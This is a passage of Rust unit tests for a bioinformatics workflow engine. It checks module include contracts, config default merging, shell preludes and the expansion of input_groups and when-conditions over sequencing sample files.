    // values only exist at run time), so the encapsulation check falls
    // back to a structural pattern match: identical literal prefix and
    // suffix against a module-internal output.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("qc.oxoflow"),
        r#"[workflow]
name = "qc"
version = "1.0.0"

[[rules]]
name = "fastqc"
input = ["raw/{sample}.fq"]
output = ["qc/{sample}.html"]
shell = "true"

[[rules]]
name = "internal"
input = ["qc/{sample}.html"]
output = ["qc/{sample}.tmp"]
shell = "true"
"#,
    )
    .unwrap();

    // (a) host reads a wildcarded pattern that structurally matches a
    // module-internal output, undeclared → warning
    let host = r#"[workflow]
name = "host"
version = "1.0.0"

[[include]]
path = "qc.oxoflow"
inputs = ["raw/{sample}.fq"]
outputs = ["qc/{sample}.html"]

[[rules]]
name = "peeker"
input = ["qc/{sample}.tmp"]
output = ["peek.txt"]
shell = "true"
"#;
    let wf = dir.path().join("host.oxoflow");
    std::fs::write(&wf, host).unwrap();
    let config = WorkflowConfig::from_file(&wf).unwrap();
    let (errors, warnings) = config.check_include_contracts();
    assert!(errors.is_empty(), "unexpected errors: {errors:?}");
    assert!(
        warnings.iter().any(|w| w.contains("qc/{sample}.tmp")),
        "wildcarded encapsulation warning must fire: {warnings:?}"
    );

    // (b) the same pattern declared in the contract → no warning
    let host2 = r#"[workflow]
name = "host"
version = "1.0.0"

[[include]]
path = "qc.oxoflow"
inputs = ["raw/{sample}.fq"]
outputs = ["qc/{sample}.html", "qc/{sample}.tmp"]

[[rules]]
name = "peeker"
input = ["qc/{sample}.tmp"]
output = ["peek.txt"]
shell = "true"
"#;
    let wf2 = dir.path().join("host2.oxoflow");
    std::fs::write(&wf2, host2).unwrap();
    let config2 = WorkflowConfig::from_file(&wf2).unwrap();
    let (errors2, warnings2) = config2.check_include_contracts();
    assert!(errors2.is_empty(), "unexpected errors: {errors2:?}");
    assert!(
        !warnings2.iter().any(|w| w.contains("qc/{sample}.tmp")),
        "declared wildcarded outputs must not warn: {warnings2:?}"
    );

    // (c) a pattern that cannot address the module's files (different
    // literal suffix) → no warning
    let host3 = r#"[workflow]
name = "host"
version = "1.0.0"

[[include]]
path = "qc.oxoflow"
inputs = ["raw/{sample}.fq"]
outputs = ["qc/{sample}.html"]

[[rules]]
name = "peeker"
input = ["qc/{sample}.bcf"]
output = ["peek.txt"]
shell = "true"
"#;
    let wf3 = dir.path().join("host3.oxoflow");
    std::fs::write(&wf3, host3).unwrap();
    let config3 = WorkflowConfig::from_file(&wf3).unwrap();
    let (errors3, warnings3) = config3.check_include_contracts();
    assert!(errors3.is_empty(), "unexpected errors: {errors3:?}");
    assert!(
        !warnings3.iter().any(|w| w.contains("qc/{sample}.bcf")),
        "patterns with different literals must not warn: {warnings3:?}"
    );
}

#[test]
fn include_contract_params_fill_in_config_defaults() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("mod.oxoflow"),
        r#"[workflow]
name = "mod"
version = "1.0.0"

[[rules]]
name = "step"
output = ["o.txt"]
shell = "echo {config.threads} > o.txt"
"#,
    )
    .unwrap();
    let host = r#"[workflow]
name = "host"
version = "1.0.0"

[[include]]
path = "mod.oxoflow"
outputs = ["o.txt"]
params = { threads = "8" }

[[rules]]
name = "use"
input = ["o.txt"]
output = ["u.txt"]
shell = "true"
"#;
    let wf = dir.path().join("host.oxoflow");
    std::fs::write(&wf, host).unwrap();
    let config = WorkflowConfig::from_file(&wf).unwrap();
    assert_eq!(
        config.config.get("threads").and_then(toml::Value::as_str),
        Some("8"),
        "params defaults must fill in config keys"
    );
}

#[test]
fn include_module_config_defaults_fill_gaps() {
    // Issue #142 M3: a module declaring `[config]` defaults keeps them
    // when included without host params — previously the run failed
    // E005 (undefined config variable) because only `[[include]]
    // params` were merged into the host config.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("mod.oxoflow"),
        r#"[workflow]
name = "mod"
version = "1.0.0"

[config]
trim_quality = "20"

[[rules]]
name = "step"
output = ["o.txt"]
shell = "echo {config.trim_quality} > o.txt"
"#,
    )
    .unwrap();

    // (a) module default fills the gap when no params are supplied
    let host = r#"[workflow]
name = "host"
version = "1.0.0"

[[include]]
path = "mod.oxoflow"
outputs = ["o.txt"]

[[rules]]
name = "use"
input = ["o.txt"]
output = ["u.txt"]
shell = "true"
"#;
    let wf = dir.path().join("host.oxoflow");
    std::fs::write(&wf, host).unwrap();
    let config = WorkflowConfig::from_file(&wf).unwrap();
    assert_eq!(
        config
            .config
            .get("trim_quality")
            .and_then(toml::Value::as_str),
        Some("20"),
        "module [config] defaults must fill gaps left by missing params"
    );

    // (b) host params win over the module default
    let host2 = r#"[workflow]
name = "host"
version = "1.0.0"

[[include]]
path = "mod.oxoflow"
outputs = ["o.txt"]
params = { trim_quality = "30" }

[[rules]]
name = "use"
input = ["o.txt"]
output = ["u.txt"]
shell = "true"
"#;
    let wf2 = dir.path().join("host2.oxoflow");
    std::fs::write(&wf2, host2).unwrap();
    let config2 = WorkflowConfig::from_file(&wf2).unwrap();
    assert_eq!(
        config2
            .config
            .get("trim_quality")
            .and_then(toml::Value::as_str),
        Some("30"),
        "host params must override the module default"
    );

    // (c) declarative `{ default = ... }` entries follow the same
    // extraction semantics as standalone validation
    std::fs::write(
        dir.path().join("dec.oxoflow"),
        r#"[workflow]
name = "dec"
version = "1.0.0"

[config]
trim_quality = { default = "25" }

[[rules]]
name = "step"
output = ["o.txt"]
shell = "echo {config.trim_quality} > o.txt"
"#,
    )
    .unwrap();
    let host3 = r#"[workflow]
name = "host"
version = "1.0.0"

[[include]]
path = "dec.oxoflow"
outputs = ["o.txt"]

[[rules]]
name = "use"
input = ["o.txt"]
output = ["u.txt"]
shell = "true"
"#;
    let wf3 = dir.path().join("host3.oxoflow");
    std::fs::write(&wf3, host3).unwrap();
    let config3 = WorkflowConfig::from_file(&wf3).unwrap();
    assert_eq!(
        config3
            .config
            .get("trim_quality")
            .and_then(toml::Value::as_str),
        Some("25"),
        "declarative module defaults must be extracted and merged"
    );
}

#[test]
fn include_module_undefined_config_key_still_errors() {
    // Issue #142 M3 regression guard: when neither the host config,
    // `[[include]] params`, nor the module's own `[config]` define a
    // referenced key, the reference stays undefined — lint still
    // reports E005.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("mod.oxoflow"),
        r#"[workflow]
name = "mod"
version = "1.0.0"

[[rules]]
name = "step"
output = ["o.txt"]
shell = "echo {config.trim_quality} > o.txt"
"#,
    )
    .unwrap();
    let host = r#"[workflow]
name = "host"
version = "1.0.0"

[[include]]
path = "mod.oxoflow"
outputs = ["o.txt"]

[[rules]]
name = "use"
input = ["o.txt"]
output = ["u.txt"]
shell = "true"
"#;
    let wf = dir.path().join("host.oxoflow");
    std::fs::write(&wf, host).unwrap();
    let config = WorkflowConfig::from_file(&wf).unwrap();
    assert!(
        !config.config.contains_key("trim_quality"),
        "a key defined nowhere must stay undefined"
    );
    let result = crate::format::validate_format(&config);
    assert!(
        !result.valid
            && result
                .errors()
                .iter()
                .any(|d| d.code == "E005" && d.message.contains("trim_quality")),
        "validation must still flag the undefined config reference, got: {:?}",
        result
            .errors()
            .iter()
            .filter(|d| d.code == "E005")
            .map(|d| d.message.as_str())
            .collect::<Vec<_>>()
    );
}

#[test]
fn include_without_contract_is_unchanged() {
    // Backward compatibility: includes that declare no interface fields
    // trigger none of the new checks.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("mod.oxoflow"),
        r#"[workflow]
name = "mod"
version = "1.0.0"

[[rules]]
name = "step"
output = ["o.txt"]
shell = "true"
"#,
    )
    .unwrap();
    let host = r#"[workflow]
name = "host"
version = "1.0.0"

[[include]]
path = "mod.oxoflow"

[[rules]]
name = "use"
input = ["o.txt"]
output = ["u.txt"]
shell = "true"
"#;
    let wf = dir.path().join("host.oxoflow");
    std::fs::write(&wf, host).unwrap();
    let config = WorkflowConfig::from_file(&wf).unwrap();
    let (errors, warnings) = config.check_include_contracts();
    assert!(
        errors.is_empty() && warnings.is_empty(),
        "{errors:?} {warnings:?}"
    );
}

#[test]
fn defaults_shell_prelude_parses_and_applies() {
    // issue #92: a workflow-global shell prelude (e.g. set -euo
    // pipefail) is opt-in, parsed from [defaults], and prepended to a
    // command on its own line.
    let config = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [defaults]
        shell_prelude = "set -euo pipefail"

        [[rules]]
        name = "s"
        output = ["out.txt"]
        shell = "echo hi > out.txt"
        "#,
    )
    .unwrap();
    assert_eq!(
        config.defaults.shell_prelude.as_deref(),
        Some("set -euo pipefail")
    );
    assert_eq!(
        config.defaults.apply_shell_prelude("echo hi > out.txt"),
        "set -euo pipefail\necho hi > out.txt"
    );

    // No prelude: the command passes through unchanged.
    let plain = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[rules]]
        name = "s"
        output = ["out.txt"]
        shell = "echo hi > out.txt"
        "#,
    )
    .unwrap();
    assert_eq!(
        plain.defaults.apply_shell_prelude("echo hi > out.txt"),
        "echo hi > out.txt"
    );
}

#[test]
fn resolve_config_list_splits_comma_joined_strings() {
    let config = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "test"

        [config]
        plain = "single_value"
        comma_list = "S1,S2,S3"
        messy_list = " S1, S2 ,,S3,"
        string_array = ["A", "B"]
        "#,
    )
    .unwrap();

    // Strings without commas keep behaving as a single value.
    assert_eq!(
        config.resolve_config_list("config.plain"),
        Some(vec!["single_value".to_string()])
    );
    // Comma-joined strings split into individual values (the form the
    // engine uses for config.samples_list / config.samples_<group>).
    assert_eq!(
        config.resolve_config_list("config.comma_list"),
        Some(vec!["S1".to_string(), "S2".to_string(), "S3".to_string()])
    );
    // Entries are trimmed and empty segments dropped.
    assert_eq!(
        config.resolve_config_list("config.messy_list"),
        Some(vec!["S1".to_string(), "S2".to_string(), "S3".to_string()])
    );
    // Arrays resolve unchanged.
    assert_eq!(
        config.resolve_config_list("config.string_array"),
        Some(vec!["A".to_string(), "B".to_string()])
    );
    // Bare keys (without the config. prefix) work too.
    assert_eq!(
        config.resolve_config_list("comma_list"),
        Some(vec!["S1".to_string(), "S2".to_string(), "S3".to_string()])
    );
}

#[test]
fn expand_inputs_resolves_injected_samples_list_per_sample() {
    // Mirrors examples/gallery/07_wgs_germline.oxoflow: the sample
    // group is the single source of truth and expand_inputs consumes
    // the auto-injected config.samples_list (a comma-joined string).
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("wgs.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "wgs"

        [[sample_groups]]
        name = "cohort"
        samples = ["NA12878", "NA12879", "NA12880"]

        [[rules]]
        name = "combine_gvcfs"
        input = []
        expand_inputs = [
            { pattern = "variants/{sample}.g.vcf.gz", variables = { sample = "config.samples_list" } }
        ]
        output = ["variants/cohort.g.vcf.gz"]
        shell = "gatk CombineGVCFs {input} -O {output[0]}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    let combine = config
        .rules
        .iter()
        .find(|r| r.name == "combine_gvcfs")
        .expect("combine_gvcfs rule should survive expansion");
    assert_eq!(
        combine.input.to_vec(),
        vec![
            "variants/NA12878.g.vcf.gz".to_string(),
            "variants/NA12879.g.vcf.gz".to_string(),
            "variants/NA12880.g.vcf.gz".to_string(),
        ]
    );
}

#[test]
fn input_groups_config_parses() {
    // Issue #227 item 3 (groupTuple pattern): `input_groups` declares a
    // filesystem pattern whose per-group-key files feed ONE instance.
    // `keep` accepts both the single-string form (`keep = "lane"`) and an
    // array form (`keep = ["lane", "read"]`).
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("groups.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "groups"

        [[rules]]
        name = "lanemerge"
        input_groups = [
            { pattern = "results/adapterremoval/{sample}_{lane}_R1.fastq.gz", group_by = "sample", keep = "lane" }
        ]
        output = ["results/merged/{sample}_R1.fastq.gz"]
        shell = "cat {input} > {output}"

        [[rules]]
        name = "seqmerge"
        input_groups = [
            { pattern = "bams/{sample}_{replicate}_{seqtype}.bam", group_by = "sample", keep = ["replicate", "seqtype"] }
        ]
        output = ["merged/{sample}.bam"]
        shell = "samtools merge {output} {input}"
        "#,
    )
    .unwrap();

    let config = WorkflowConfig::from_file(&workflow_path).unwrap();
    let lanemerge = config
        .rules
        .iter()
        .find(|r| r.name == "lanemerge")
        .expect("lanemerge rule");
    assert_eq!(lanemerge.input_groups.len(), 1);
    let g = &lanemerge.input_groups[0];
    assert_eq!(
        g.pattern,
        "results/adapterremoval/{sample}_{lane}_R1.fastq.gz"
    );
    assert_eq!(g.group_by, "sample");
    // Single-string `keep` normalizes to a one-element list.
    assert_eq!(g.keep.as_deref(), Some(&["lane".to_string()][..]));

    let seqmerge = config
        .rules
        .iter()
        .find(|r| r.name == "seqmerge")
        .expect("seqmerge rule");
    assert_eq!(
        seqmerge.input_groups[0].keep.as_deref(),
        Some(&["replicate".to_string(), "seqtype".to_string()][..])
    );
}

#[test]
fn input_groups_fans_rule_into_one_instance_per_group_key() {
    // The groupTuple expansion: files on disk matching the pattern are
    // grouped by the `group_by` wildcard; each group key becomes one rule
    // instance whose `{input}` renders ALL of the group's files (sorted)
    // and whose wildcard map binds the key plus the first occurrence of
    // every other pattern wildcard. Per-group value lists are exposed as
    // `{input_group.<wildcard>}`.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("merge.oxoflow");
    for file in [
        "raw/S1_L1_R1.fastq.gz",
        "raw/S1_L2_R1.fastq.gz",
        "raw/S2_L1_R1.fastq.gz",
    ] {
        let path = dir.path().join(file);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, file).unwrap();
    }
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "merge"

        [[rules]]
        name = "lanemerge"
        input_groups = [
            { pattern = "raw/{sample}_{lane}_R1.fastq.gz", group_by = "sample" }
        ]
        output = ["merged/{sample}_R1.fastq.gz"]
        shell = "cat {input} > merged/{sample}_R1.fastq.gz && echo lanes: {input_group.lane}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(names, vec!["lanemerge_S1", "lanemerge_S2"]);

    let s1 = config
        .rules
        .iter()
        .find(|r| r.name == "lanemerge_S1")
        .expect("S1 instance");
    assert_eq!(
        s1.input.to_vec(),
        vec![
            "raw/S1_L1_R1.fastq.gz".to_string(),
            "raw/S1_L2_R1.fastq.gz".to_string(),
        ]
    );
    assert_eq!(s1.output.to_vec(), vec!["merged/S1_R1.fastq.gz"]);
    assert!(
        s1.input_groups.is_empty(),
        "instances must not carry the input_groups declaration"
    );
    // The shell baked the instance map ({sample} = key, {lane} = first
    // occurrence) and the space-joined {input_group.lane} list; {input}
    // stays for execution-time rendering.
    assert_eq!(
        s1.shell.as_deref(),
        Some("cat {input} > merged/S1_R1.fastq.gz && echo lanes: L1 L2")
    );
    // Readiness attribution (issue #63) records the group key.
    assert_eq!(
        config.expansion_samples.get("lanemerge_S1"),
        Some(&vec!["S1".to_string()])
    );
    // Per-instance bindings for expand_inputs pattern resolution.
    let s1_bindings = config.expansion_values.get("lanemerge_S1").unwrap();
    assert_eq!(s1_bindings.get("sample").map(String::as_str), Some("S1"));
    assert_eq!(s1_bindings.get("lane").map(String::as_str), Some("L1"));

    let s2 = config
        .rules
        .iter()
        .find(|r| r.name == "lanemerge_S2")
        .expect("S2 instance");
    assert_eq!(s2.input.to_vec(), vec!["raw/S2_L1_R1.fastq.gz"]);
}

/// Build the two-group input_groups fixture (`S1` has two lanes, `S2` one)
/// whose rule carries `when = <when>` and return the expanded config.
fn expand_input_groups_with_when(when: &str) -> (tempfile::TempDir, WorkflowConfig) {
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("merge.oxoflow");
    for file in [
        "raw/S1_L1_R1.fastq.gz",
        "raw/S1_L2_R1.fastq.gz",
        "raw/S2_L1_R1.fastq.gz",
    ] {
        let path = dir.path().join(file);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, file).unwrap();
    }
    std::fs::write(
        &workflow_path,
        format!(
            r#"
            [workflow]
            name = "merge"

            [[rules]]
            name = "lanemerge"
            input_groups = [
                {{ pattern = "raw/{{sample}}_{{lane}}_R1.fastq.gz", group_by = "sample" }}
            ]
            output = ["merged/{{sample}}_R1.fastq.gz"]
            when = "{when}"
            shell = "cat {{input}} > merged/{{sample}}_R1.fastq.gz"
            "#
        ),
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    (dir, config)
}

#[test]
fn input_groups_when_bakes_instance_placeholders_as_quoted_literals() {
    // Issue #1717 review: `when = "{sample} == 'S1'"` must evaluate per
    // instance. Bare `{sample}` is baked to a quoted literal before the
    // generic group text pass (which would splice `S1 == 'S1'` — a bare
    // atom the fail-closed evaluator decides false), and the non-matching
    // S2 instance is dropped at plan time.
    let (dir, config) = expand_input_groups_with_when("{sample} == 'S1'");
    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(
        names,
        vec!["lanemerge_S1"],
        "only the matching instance enters the plan"
    );
    let s1 = &config.rules[0];
    let baked = s1.when.as_deref().expect("kept instance keeps its when");
    assert_eq!(baked, "'S1' == 'S1'");
    assert!(
        crate::executor::process::evaluate_condition_with_wildcards_and_base_dir(
            baked,
            &config.config,
            &HashMap::new(),
            Some(dir.path()),
        ),
        "baked literal comparison must re-evaluate true at execution"
    );
    // The dropped S2 output is recorded so a consumer's expand_inputs
    // does not bake a dead literal.
    assert!(
        config
            .when_skipped_outputs
            .contains("merged/S2_R1.fastq.gz"),
        "dropped instance output recorded: {:?}",
        config.when_skipped_outputs
    );
}

#[test]
fn input_groups_when_truthiness_bakes_to_literal_bool() {
    // `when = "{sample}"` is a truthiness position: the baked instance
    // carries the literal `true` (never a bare identifier), so every
    // non-empty group key survives expansion and execution.
    let (dir, config) = expand_input_groups_with_when("{sample}");
    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(names, vec!["lanemerge_S1", "lanemerge_S2"]);
    for rule in &config.rules {
        let baked = rule.when.as_deref().expect("when preserved");
        assert_eq!(baked, "true", "{} truthiness bakes to true", rule.name);
        assert!(
            crate::executor::process::evaluate_condition_with_wildcards_and_base_dir(
                baked,
                &config.config,
                &HashMap::new(),
                Some(dir.path()),
            )
        );
    }
}

#[test]
fn input_groups_when_composes_comparison_and_len_on_instance_placeholders() {
    // `{sample} != 'S1' && len({sample}) == 2`: only S2 survives; its
    // baked condition quotes both operands (`'S2' != 'S1'` and
    // `len('S2') == 2`) so the execution-time re-check agrees with the
    // expansion-time decision.
    let (_dir, config) = expand_input_groups_with_when("{sample} != 'S1' && len({sample}) == 2");
    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(names, vec!["lanemerge_S2"]);
    let s2 = &config.rules[0];
    assert_eq!(s2.when.as_deref(), Some("'S2' != 'S1' && len('S2') == 2"));
    assert!(
        crate::executor::process::evaluate_condition_with_wildcards_and_base_dir(
            s2.when.as_deref().unwrap(),
            &config.config,
            &HashMap::new(),
            None,
        ),
        "baked composed condition must evaluate true"
    );
}

#[test]
fn input_groups_emits_workflow_absolute_paths_when_workdir_differs() {
    // Issue #427: with a run workdir distinct from the workflow directory,
    // rule shells run with cwd = workdir — a workflow-relative disk-scan
    // path in `{input}` would not resolve from there. The scan still walks
    // the workflow directory, but the emitted paths are workflow-absolute.
    // Producer outputs (Source 2) stay workdir-relative.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("merge.oxoflow");
    for file in ["raw/S1_L1_R1.fastq.gz", "raw/S1_L2_R1.fastq.gz"] {
        let path = dir.path().join(file);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, file).unwrap();
    }
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "merge"

        [[rules]]
        name = "lanemerge"
        input_groups = [
            { pattern = "raw/{sample}_{lane}_R1.fastq.gz", group_by = "sample" }
        ]
        output = ["merged/{sample}_R1.fastq.gz"]
        shell = "cat {input} > merged/{sample}_R1.fastq.gz"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    // A run workdir elsewhere (e.g. /analysis): ≠ base_dir.
    config.runtime_workdir = Some(std::path::PathBuf::from("/analysis"));
    config.expand_wildcards().unwrap();

    let s1 = config
        .rules
        .iter()
        .find(|r| r.name == "lanemerge_S1")
        .expect("S1 instance");
    let wf = dir.path().display().to_string();
    assert_eq!(
        s1.input.to_vec(),
        vec![
            format!("{wf}/raw/S1_L1_R1.fastq.gz"),
            format!("{wf}/raw/S1_L2_R1.fastq.gz"),
        ]
    );
    // Output stays workdir-relative — it is a run artifact.
    assert_eq!(s1.output.to_vec(), vec!["merged/S1_R1.fastq.gz"]);

    // No runtime workdir (or equal to the workflow dir) → raw emission,
    // unchanged from history.
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    let s1 = config
        .rules
        .iter()
        .find(|r| r.name == "lanemerge_S1")
        .unwrap();
    assert_eq!(
        s1.input.to_vec(),
        vec!["raw/S1_L1_R1.fastq.gz", "raw/S1_L2_R1.fastq.gz"]
    );
}

#[test]
fn input_groups_intersects_declared_sample_set() {
    // #246: the discovery domain of an input_groups rule is the
    // FILESYSTEM, not the declared sample set — stale files for
    // undeclared samples (a prior run's leftovers) instantiated orphan
    // rules that executed with zero DAG consumers. When the workflow
    // declares a sample domain (sample_groups/pairs/sample_pattern),
    // group keys outside it are pruned at plan time with a warning.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("merge.oxoflow");
    for sample in ["S1", "S2", "S3"] {
        let path = dir.path().join(format!("raw/{sample}_R1.fastq.gz"));
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, "").unwrap();
    }
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "merge"

        [[sample_groups]]
        name = "grp"
        samples = ["S1", "S2"]

        [[rules]]
        name = "merge"
        input_groups = [
            { pattern = "raw/{sample}_R1.fastq.gz", group_by = "sample" }
        ]
        output = ["merged/{sample}.fq"]
        shell = "cat {input} > {output[0]}"
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    // S3 exists on disk but is not a declared sample — pruned.
    assert_eq!(names, vec!["merge_S1", "merge_S2"]);
}

#[test]
fn input_groups_keeps_replicate_suffix_group_keys() {
    // The upstream groupTuple replicate convention names replicate samples
    // `<base>_REP<n>` (S1_REP1 …) and groups their files by the BASE id —
    // the group key (`S1`) is intentionally not a declared sample. A key
    // that is an `_REP<n>`-suffixed form of a declared sample stays in the
    // domain; genuinely unrelated keys are still pruned.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("reps.oxoflow");
    // Files follow the replicate convention: the pattern's `{sample}`
    // captures only the base id (`S1`), `{rep}` the replicate number.
    for base in ["S1", "S2", "S9"] {
        for rep in ["1", "2"] {
            let path = dir
                .path()
                .join(format!("bams/{base}_REP{rep}.mLb.sorted.bam"));
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(&path, "").unwrap();
        }
    }
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "reps"

        [[sample_groups]]
        name = "cohort"
        samples = ["S1_REP1", "S1_REP2", "S2_REP1"]

        [[rules]]
        name = "merge_replicates"
        input_groups = [
            { pattern = "bams/{sample}_REP{rep}.mLb.sorted.bam", group_by = "sample" }
        ]
        output = ["merged/{sample}.bam"]
        shell = "cat {input} > {output[0]}"
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    let mut names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    names.sort();
    // S1/S2 fold from their `_REP` members (keys are base ids, declared
    // samples are `S1_REP1` …); S9's key matches nothing declared — pruned.
    assert_eq!(names, vec!["merge_replicates_S1", "merge_replicates_S2"]);
}

#[test]
fn input_groups_non_sample_group_key_keeps_filesystem_domain() {
    // The declared-set intersection applies ONLY when the group key is
    // the sample dimension (`group_by = "sample"`). Other keys
    // (chipseq-style `group_by = "meta.antibody"`) are orthogonal to the
    // sample set and must keep their filesystem domain.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("ab.oxoflow");
    std::fs::write(
        dir.path().join("samples.tsv"),
        "sample\tantibody\nS1\tA1\nS2\tA2\n",
    )
    .unwrap();
    for sample in ["S1", "S2"] {
        let path = dir.path().join(format!("bams/{sample}.bam"));
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, "").unwrap();
    }
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "ab"
        metadata_file = "samples.tsv"

        [[sample_groups]]
        name = "grp"
        samples = ["S1", "S2"]

        [[rules]]
        name = "concat"
        input_groups = [
            { pattern = "bams/{sample}.bam", group_by = "meta.antibody" }
        ]
        output = ["consensus/{antibody}.peaks.bed"]
        shell = "touch {output[0]}"
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    // Keys are antibody values (A1/A2), not sample names — no pruning.
    assert_eq!(names, vec!["concat_A1", "concat_A2"]);
}

#[test]
fn input_groups_matches_zero_files_drops_rule_with_warning() {
    // A group key that matches zero files is not instantiated — no
    // instance means nothing to run (issue #227 item 3 skip semantics).
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("empty.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "empty"

        [[rules]]
        name = "noop"
        input_groups = [
            { pattern = "missing/{sample}_{lane}_R1.fastq.gz", group_by = "sample" }
        ]
        output = ["merged/{sample}_R1.fastq.gz"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    assert!(
        config.rules.iter().all(|r| r.name != "noop"),
        "zero-match input_groups rule must not be instantiated"
    );
}

#[test]
fn input_groups_absolute_reads_dir_override_discovers_files() {
    // Issue #425: an ABSOLUTE config override in an input_groups pattern
    // (`reads_dir=/abs/reads`) never matched — the tree walkers match
    // relative paths against a `^`-anchored regex, so the rule dropped
    // with "matched no files" while the identical relative override
    // worked. Discovery must split off the pattern's literal directory
    // prefix, scan it, and emit paths valid from the execution cwd
    // (absolute — rule shells run with cwd = workdir).
    let dir = tempfile::tempdir().unwrap();
    let data = tempfile::tempdir().unwrap();
    let reads = data.path().join("reads");
    for file in ["S1_R1.fastq.gz", "S1_R2.fastq.gz", "S2_R1.fastq.gz"] {
        let path = reads.join(file);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, file).unwrap();
    }
    let workflow_path = dir.path().join("merge.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "merge"

        [config]
        reads_dir = "/nonexistent/default"

        [[rules]]
        name = "cat_reads"
        input_groups = [
            { pattern = "{config.reads_dir}/{sample}_R{read}.fastq.gz", group_by = "sample" }
        ]
        output = ["merged/{sample}.fq"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    // Absolute override: the exact #425 repro shape.
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    let reads_str = reads.to_string_lossy().to_string();
    config.config.insert(
        "reads_dir".to_string(),
        toml::Value::String(reads_str.clone()),
    );
    config.expand_wildcards().unwrap();

    let names: Vec<&str> = config.rules.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(
        names,
        vec!["cat_reads_S1", "cat_reads_S2"],
        "absolute reads_dir must discover both samples"
    );
    let s1 = config
        .rules
        .iter()
        .find(|r| r.name == "cat_reads_S1")
        .expect("S1 instance");
    // Paths are emitted absolute (execution cwd is the workdir, not the
    // workflow dir), preserving the per-sample read grouping.
    assert_eq!(
        s1.input.to_vec(),
        vec![
            format!("{reads_str}/S1_R1.fastq.gz"),
            format!("{reads_str}/S1_R2.fastq.gz"),
        ]
    );

    // Relative override still matches (regression guard). The tree walk
    // does not descend symlinked dirs (followlinks=False), so the relative
    // case gets real files under the workflow root.
    let rel_reads = dir.path().join("reads");
    std::fs::create_dir_all(&rel_reads).unwrap();
    for file in ["S1_R1.fastq.gz", "S1_R2.fastq.gz", "S2_R1.fastq.gz"] {
        std::fs::write(rel_reads.join(file), file).unwrap();
    }
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config
        .config
        .insert("reads_dir".to_string(), toml::Value::String("reads".into()));
    config.expand_wildcards().unwrap();
    assert!(
        config.rules.iter().any(|r| r.name == "cat_reads_S1"),
        "relative reads_dir keeps working"
    );
    let s1_rel = config
        .rules
        .iter()
        .find(|r| r.name == "cat_reads_S1")
